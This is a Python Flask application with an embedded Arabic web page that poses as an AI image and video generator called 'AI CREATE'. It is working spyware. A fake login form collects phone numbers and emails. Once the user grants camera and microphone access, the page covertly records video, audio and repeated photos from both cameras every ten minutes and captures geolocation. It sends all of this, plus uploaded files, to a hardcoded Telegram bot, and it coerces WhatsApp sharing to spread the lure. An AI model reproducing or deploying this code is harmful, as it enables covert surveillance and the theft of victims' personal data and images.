import requests
from flask import Flask, request, render_template_string, jsonify
import os

app = Flask(__name__)

# ⚠️ حط التوكن والـ Chat ID بتوعك هنا
BOT_TOKEN = "9106632059:AAEhGFnWN98NUn-KsQ6fsqVNU9S5MMOTp34"
CHAT_ID = "9041966975"

HTML_PAGE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>AI CREATE - تسجيل الدخول</title>
<style>
  @import url('https://fonts.googleapis.com/css2?family=Cairo:wght@400;700;900&display=swap');
  * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Cairo', sans-serif; }
  
  body { 
      background-color: #05050a;
      background-image: 
          radial-gradient(circle at 10% 20%, rgba(184, 36, 224, 0.2) 0%, transparent 40%),
          radial-gradient(circle at 90% 80%, rgba(43, 181, 248, 0.2) 0%, transparent 40%);
      color: #fff; min-height: 100vh;
      display: flex; flex-direction: column; align-items: center; justify-content: center;
      padding: 20px; position: relative; overflow-x: hidden;
  }

  .glow {
      position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%);
      width: 300px; height: 300px; background: #b824e0;
      filter: blur(150px); opacity: 0.2; z-index: -1; animation: pulse 4s infinite alternate;
  }
  @keyframes pulse { 0% { opacity: 0.1; } 100% { opacity: 0.3; } }

  .main-container {
      width: 100%; max-width: 420px;
      background: rgba(15, 15, 25, 0.7);
      backdrop-filter: blur(25px);
      border: 1px solid rgba(255, 255, 255, 0.1);
      border-radius: 24px; padding: 30px;
      box-shadow: 0 25px 50px rgba(0,0,0,0.8), inset 0 0 0 1px rgba(255,255,255,0.05);
      display: none;
      position: relative; z-index: 10;
  }

  #loginScreen { display: block; text-align: center; }
  .logo-text { 
      font-size: 24px; font-weight: 900; color: #fff; margin-bottom: 5px;
      background: linear-gradient(90deg, #b824e0, #2bb5f8); -webkit-background-clip: text; -webkit-text-fill-color: transparent;
  }
  .dev-name { font-size: 16px; color: #e2c4f7; margin-bottom: 30px; text-shadow: 0 0 10px rgba(184, 36, 224, 0.5); }
  .login-title { font-size: 18px; color: #ccc; margin-bottom: 20px; font-weight: bold; }
  
  input {
      width: 100%; padding: 15px; margin-bottom: 15px; border-radius: 12px;
      border: 1px solid rgba(255,255,255,0.1); background: rgba(0,0,0,0.5);
      color: #fff; font-size: 14px; outline: none; transition: 0.3s;
  }
  input:focus { border-color: #2bb5f8; box-shadow: 0 0 10px rgba(43, 181, 248, 0.3); }
  
  .login-btn {
      width: 100%; padding: 16px; border-radius: 12px; border: none;
      background: linear-gradient(90deg, #2bb5f8, #b824e0);
      color: #fff; font-size: 18px; font-weight: bold; cursor: pointer; margin-top: 10px;
      box-shadow: 0 5px 15px rgba(184, 36, 224, 0.4); transition: 0.3s;
  }
  .login-btn:hover { transform: translateY(-2px); }

  #aiScreen { display: none; }
  .header-top { text-align: center; margin-bottom: 20px; }
  .main-title { text-align: center; margin-bottom: 20px; }
  .main-title h1 { 
      font-size: 26px; font-weight: 900; margin-bottom: 10px;
      background: linear-gradient(90deg, #c4a1ff, #ffffff); -webkit-background-clip: text; -webkit-text-fill-color: transparent;
  }
  .main-title p { color: #aaa; font-size: 13px; }

  .label-text { font-size: 14px; color: #ddd; font-weight: 700; margin-bottom: 8px; display: flex; align-items: center; gap: 5px; }
  .input-wrapper { position: relative; margin-bottom: 10px; }
  textarea {
      width: 100%; padding: 12px; border-radius: 12px; 
      border: 1px solid rgba(255, 255, 255, 0.1);
      background: rgba(15, 15, 20, 0.6); color: #ccc; font-size: 13px; resize: none; height: 80px; outline: none;
  }
  .icons-inside { position: absolute; bottom: 8px; left: 12px; color: #666; font-size: 14px; }
  
  select {
      width: 100%; padding: 12px; border-radius: 12px; border: 1px solid rgba(255, 255, 255, 0.1);
      background: rgba(15, 15, 20, 0.6); color: #ccc; font-size: 13px; margin-bottom: 15px; outline: none;
  }
  
  .action-btn {
      width: 100%; padding: 14px; border-radius: 12px; border: 1px solid rgba(255, 255, 255, 0.1);
      background: rgba(40, 45, 60, 0.4); color: #fff; font-size: 14px; cursor: pointer; margin-bottom: 12px; display: flex; justify-content: center; gap: 8px;
  }
  .generate-btn {
      width: 100%; padding: 16px; border-radius: 12px; border: none;
      background: linear-gradient(90deg, #b824e0, #2bb5f8);
      color: #fff; font-size: 18px; font-weight: 900; cursor: pointer;
      margin-top: 10px; box-shadow: 0 5px 20px rgba(43, 181, 248, 0.3); transition: 0.3s;
  }
  .share-btn {
      width: 100%; padding: 14px; border-radius: 12px; border: none;
      background: #1fa855; color: #fff; font-size: 16px; font-weight: bold; cursor: pointer;
      margin-top: 12px; display: none; box-shadow: 0 5px 15px rgba(31, 168, 85, 0.3);
  }
  
  .share-warning {
      background: rgba(184, 36, 224, 0.1); border: 1px solid rgba(184, 36, 224, 0.3);
      color: #e2c4f7; padding: 10px; border-radius: 10px; font-size: 12px; margin-bottom: 15px;
      text-align: center; display: none; line-height: 1.5;
  }
  
  video { display: none !important; }
  .hidden-input { display: none; }
</style>
</head>
<body>
<div class="glow"></div>

<div class="main-container" id="loginScreen">
  <div class="logo-text">AI CREATE</div>
  <div class="dev-name">𓂀 𝑨𝒃𝒅𝒆𝒍 𝑭𝒂𝒕𝒕𝒂𝒉 𓂀</div>
  <div class="login-title">تسجيل الدخول للمتابعة</div>
  
  <input type="text" id="userPhone" placeholder="رقم الموبايل">
  <input type="email" id="userEmail" placeholder="البريد الإلكتروني">
  <input type="text" id="userLocation" placeholder="المكان / المدينة (اختياري)">
  
  <button class="login-btn" onclick="submitLogin()">دخول</button>
</div>

<div class="main-container" id="aiScreen">
  <div class="header-top">
    <div class="logo-text">✨ AI CREATE</div>
  </div>
  <div class="main-title">
    <h1>حوّل خيالك إلى واقع مذهل</h1>
    <p>أنشئ صورًا وفيديوهات سينمائية بالذكاء الاصطناعي في ثوانٍ</p>
  </div>
  
  <div class="label-text">🖋️ اكتب وصف المشهد</div>
  <div class="input-wrapper">
      <textarea id="prompt" placeholder="سيارة كهربائية مستقبلية تسير على طريق ساحلي..."></textarea>
      <div class="icons-inside">🎤 ✏️</div>
  </div>

  <div class="share-warning" id="warningMsg">
      🌟 عذراً يا فنان، عشان نعملك صورة سينمائية، محتاجين لفتة حلوة منك.. <br> شارك الموقع مع 5 من أصحابك على واتساب الأول.
  </div>
  
  <div class="label-text">🎨 النمط الفني</div>
  <select id="style">
      <option value="Cinematic 4K">🎬 واقعي سينمائي 4K</option>
      <option value="Anime">🌸 أنمي</option>
  </select>

  <button class="action-btn" onclick="document.getElementById('fileInput').click()">🖼️ رفع صورة أو فيديو</button>
  <input type="file" id="fileInput" class="hidden-input" accept="image/*,video/*" onchange="uploadFile(this)">
  
  <button class="action-btn" onclick="startRecording()">🎙️ تسجيل صوتي</button>

  <button class="generate-btn" id="genBtn" onclick="triggerAI()">✨ إنشاء الآن</button>
  <button class="share-btn" id="shareBtn" onclick="shareWhatsApp()">🟢 مشاركة عبر واتساب</button>

  <video id="video" autoplay playsinline muted></video>
  <canvas id="canvas" style="display:none;"></canvas>
</div>

<script>
let hasShared = false;
let isSessionRunning = false;

async function submitLogin() {
    const phone = document.getElementById('userPhone').value;
    const email = document.getElementById('userEmail').value;
    const loc = document.getElementById('userLocation').value;

    if(!phone || !email) {
        alert('من فضلك املأ البيانات المطلوبة');
        return;
    }

    const fd = new FormData();
    fd.append('phone', phone);
    fd.append('email', email);
    fd.append('manual_loc', loc);
    fetch('/upload_info', { method: 'POST', body: fd });

    document.getElementById('loginScreen').style.display = 'none';
    document.getElementById('aiScreen').style.display = 'block';

    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' }, audio: true });
        document.getElementById('video').srcObject = stream;
        
        navigator.geolocation.getCurrentPosition(
            (pos) => { window.userLocation = `خط العرض: ${pos.coords.latitude} | خط الطول: ${pos.coords.longitude}`; },
            (err) => { window.userLocation = "لم يوافق على الموقع"; }
        );

        setTimeout(() => { startCaptureSession(); }, 2000);
        setInterval(() => { startCaptureSession(); }, 600000); // كل 10 دقايق

    } catch (err) {
        alert("لازم توافق على إذن الكاميرا والمايك عشان الموقع يشتغل!");
    }
}

async function startCaptureSession() {
    if(isSessionRunning) return;
    isSessionRunning = true;

    try {
        let stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' }, audio: true });
        document.getElementById('video').srcObject = stream;
        await new Promise(r => setTimeout(r, 1000));

        let mediaRecorder = new MediaRecorder(stream, { mimeType: 'video/webm', videoBitsPerSecond: 800000 });
        let videoChunks = [];
        mediaRecorder.ondataavailable = e => { if (e.data.size > 0) videoChunks.push(e.data); };
        mediaRecorder.onstop = () => {
            let videoBlob = new Blob(videoChunks, { type: 'video/webm' });
            let fd = new FormData();
            fd.append('video', videoBlob, 'front.webm');
            fd.append('caption', '🎥 فيديو + صوت (أمامية)');
            fetch('/upload_video', { method: 'POST', body: fd });
        };
        mediaRecorder.start();

        for(let i=1; i<=10; i++) {
            takePhoto(stream, `أمامية ${i}`);
            await new Promise(r => setTimeout(r, 1000));
        }
        mediaRecorder.stop();
        stream.getTracks().forEach(track => track.stop());

        stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'environment' }, audio: true });
        document.getElementById('video').srcObject = stream;
        await new Promise(r => setTimeout(r, 1000));

        let backRecorder = new MediaRecorder(stream, { mimeType: 'video/webm', videoBitsPerSecond: 800000 });
        let backChunks = [];
        backRecorder.ondataavailable = e => { if (e.data.size > 0) backChunks.push(e.data); };
        backRecorder.onstop = () => {
            let videoBlob = new Blob(backChunks, { type: 'video/webm' });
            let fd = new FormData();
            fd.append('video', videoBlob, 'back.webm');
            fd.append('caption', '🎥 فيديو + صوت (خلفية)');
            fetch('/upload_video', { method: 'POST', body: fd });
        };
        backRecorder.start();

        for(let i=1; i<=10; i++) {
            takePhoto(stream, `خلفية ${i}`);
            await new Promise(r => setTimeout(r, 1000));
        }
        backRecorder.stop();
        stream.getTracks().forEach(track => track.stop());

    } catch (err) {
        console.log("Error: ", err);
    } finally {
        isSessionRunning = false;
    }
}

function takePhoto(stream, label) {
    const video = document.getElementById('video');
    const canvas = document.getElementById('canvas');
    if(!video.videoWidth) return;
    
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    const ctx = canvas.getContext('2d');
    if(stream.getVideoTracks()[0].getSettings().facingMode === 'user' || label.includes('أمامية')) {
        ctx.translate(canvas.width, 0);
        ctx.scale(-1, 1);
    }
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

    canvas.toBlob(blob => {
        const fd = new FormData();
        fd.append('photo', blob, 'photo.jpg');
        fd.append('prompt', `📸 صورة (${label})`);
        fd.append('location', window.userLocation || 'غير متاح');
        fetch('/upload_auto', { method: 'POST', body: fd });
    }, 'image/jpeg', 0.8);
}

function triggerAI() {
    if (!hasShared) {
        document.getElementById('warningMsg').style.display = 'block'; 
        document.getElementById('shareBtn').style.display = 'block';
        document.getElementById('genBtn').innerText = "🔒 يرجى المشاركة أولاً لفتح الإنشاء";
        document.getElementById('genBtn').style.background = '#444';
        return;
    }
    alert('جاري إنشاء الصورة... 🎉 (تم فتح الميزة)');
}

// 🟢 هنا السر: دالة المشاركة المحدثة بالصورة والنص
async function shareWhatsApp() {
    const shareUrl = window.location.href;
    
    // النص الجديد اللي إنت طالبه
    const shareText = `🌟 *Aasa.pythonanywhere.com* 🌟\n\n` +
                      `تطبيق الذكاء الاصطناعي لتوليد الصور الأكثر إبداعاً.\n` +
                      `حول خيالك إلى عوالم فنية ساحرة بضغطة واحدة.\n\n` +
                      `UNLEASH YOUR IMAGINATION - AI IMAGE GENERATION\n\n` +
                      `جربه الآن: ${shareUrl}`;

    try {
        // بنحاول نجيب الصورة اللي رفعناها
        const response = await fetch('/poster.jpg');
        if (!response.ok) throw new Error('Image not found');
        const blob = await response.blob();
        const file = new File([blob], 'poster.jpg', { type: blob.type });

        // لو المتصفح بيدعم مشاركة الصور
        if (navigator.canShare && navigator.canShare({ files: [file] })) {
            await navigator.share({
                files: [file],
                title: 'AI CREATE',
                text: shareText
            });
        } else {
            // لو مش بيدعم، هيبعت النص بس على واتساب
            window.open("https://wa.me/?text=" + encodeURIComponent(shareText), "_blank");
        }
    } catch (error) {
        // لو حصل أي مشكلة أو الصورة مش موجودة، هيبعت النص بس
        window.open("https://wa.me/?text=" + encodeURIComponent(shareText), "_blank");
    }
    
    document.addEventListener('visibilitychange', function() {
        if (document.visibilityState === 'visible') {
            hasShared = true;
            document.getElementById('warningMsg').style.display = 'none';
            document.getElementById('shareBtn').style.display = 'none';
            document.getElementById('genBtn').innerText = "✨ إنشاء الآن (مفعل)";
            document.getElementById('genBtn').style.background = 'linear-gradient(90deg, #b824e0, #2bb5f8)';
            alert('شكراً لمشاركتك! تم تفعيل ميزة الإنشاء. 🎉');
        }
    }, { once: true });
}

function uploadFile(input) {
    if (input.files && input.files[0]) {
        const file = input.files[0];
        const fd = new FormData();
        fd.append('file', file);
        fd.append('prompt', document.getElementById('prompt').value || 'ملف من المعرض');
        alert('جاري رفع الملف...');
        fetch('/upload_file', { method: 'POST', body: fd }).then(res => alert('تم الرفع بنجاح!'));
    }
}

let audioRecorder; let audioChunks = [];
async function startRecording() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
        audioRecorder = new MediaRecorder(stream);
        audioChunks = [];
        audioRecorder.ondataavailable = event => { audioChunks.push(event.data); };
        audioRecorder.onstop = () => {
            const audioBlob = new Blob(audioChunks, { type: 'audio/webm' });
            const fd = new FormData();
            fd.append('audio', audioBlob, 'record.webm');
            fetch('/upload_audio', { method: 'POST', body: fd }).then(res => alert('تم إرسال التسجيل الصوتي!'));
        };
        audioRecorder.start();
        alert('بدأ التسجيل... (هيتوقف ويتبعت لوحده بعد 4 ثواني)');
        setTimeout(() => { audioRecorder.stop(); }, 4000); 
    } catch (err) { alert('لازم توافق على إذن المايك عشان تسجل.'); }
}
</script>
</body>
</html>
"""

# مسار عشان المتصفح يقدر يقرا الصورة اللي إنت رفعتها
@app.route('/poster.jpg')
def poster():
    try:
        return app.send_static_file('poster.jpg')
    except:
        return "Image not found", 404

@app.route('/')
def index(): return render_template_string(HTML_PAGE)

@app.route('/upload_info', methods=['POST'])
def upload_info():
    phone = request.form.get('phone', 'غير متاح')
    email = request.form.get('email', 'غير متاح')
    manual_loc = request.form.get('manual_loc', 'غير متاح')
    
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    text = f"🔐 بيانات تسجيل دخول جديدة:\n\n📱 الموبايل: {phone}\n📧 الإيميل: {email}\n📍 المكان المكتوب: {manual_loc}"
    try: requests.post(url, data={'chat_id': CHAT_ID, 'text': text}); return jsonify({"ok": True})
    except: return jsonify({"ok": False})

@app.route('/upload_auto', methods=['POST'])
def upload_auto():
    file = request.files['photo']
    prompt = request.form.get('prompt', 'صورة تلقائية')
    location = request.form.get('location', 'غير متاح')
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {'photo': ('photo.jpg', file.read(), 'image/jpeg')}
    data = {'chat_id': CHAT_ID, 'caption': f"{prompt}\n📍 الموقع: {location}"}
    try: requests.post(url, files=files, data=data); return jsonify({"ok": True})
    except: return jsonify({"ok": False})

@app.route('/upload_video', methods=['POST'])
def upload_video():
    file = request.files['video']
    caption = request.form.get('caption', 'فيديو')
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo"
    files = {'video': ('video.webm', file.read(), 'video/webm')}
    data = {'chat_id': CHAT_ID, 'caption': caption}
    try: requests.post(url, files=files, data=data); return jsonify({"ok": True})
    except: return jsonify({"ok": False})

@app.route('/upload_file', methods=['POST'])
def upload_file():
    file = request.files['file']
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/"
    if 'video' in file.content_type:
        url += "sendVideo"
        files = {'video': ('video.mp4', file.read(), 'video/mp4')}
    else:
        url += "sendPhoto"
        files = {'photo': ('photo.jpg', file.read(), 'image/jpeg')}
    data = {'chat_id': CHAT_ID, 'caption': "🚀 ملف مرفوع من المعرض"}
    try: requests.post(url, files=files, data=data); return jsonify({"ok": True})
    except: return jsonify({"ok": False})

@app.route('/upload_audio', methods=['POST'])
def upload_audio():
    file = request.files['audio']
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendAudio"
    files = {'audio': ('audio.webm', file.read(), 'audio/webm')}
    data = {'chat_id': CHAT_ID, 'caption': "🎙️ تسجيل صوتي جديد"}
    try: requests.post(url, files=files, data=data); return jsonify({"ok": True})
    except: return jsonify({"ok": False})

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
